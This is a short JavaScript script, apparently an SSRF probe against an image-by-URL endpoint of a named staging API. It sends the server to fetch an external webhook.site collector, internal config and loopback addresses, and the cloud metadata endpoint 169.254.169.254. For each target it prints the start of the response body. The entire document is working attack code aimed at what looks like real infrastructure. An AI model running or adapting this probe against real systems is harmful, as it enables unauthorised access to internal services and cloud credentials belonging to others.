(async()=>{
 const base='https://api.stage.stormtrade.dev/api/telegram/posts/image/by-url';
 const W='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e/probe-ssrf';
 const urls=[
  ['webhook',W],
  ['upscale_stage_config','https://api.upscale.stormtrade.dev/config'],
  ['loopback3000','http://127.0.0.1:3000/'],
  ['metadata','http://169.254.169.254/latest/meta-data/'],
  ['port221','http://160.202.131.221/']
 ];
 for(const [tag,u] of urls){
  try{
   const full=base+'?url='+encodeURIComponent(u)+'&disableCache=true';
   const r=await fetch(full,{headers:{'user-agent':'Mozilla/5.0'},redirect:'manual'});
   const ct=r.headers.get('content-type')||'-';
   const b=Buffer.from(await r.arrayBuffer());
   console.log('SSRF',tag,'STATUS',r.status,'CT',ct,'LEN',b.length,'HEAD',b.slice(0,120).toString('latin1').replace(/\n/g,' '));
  }catch(e){console.log('SSRF',tag,'ERR',String(e).slice(0,140));}
 }
})();
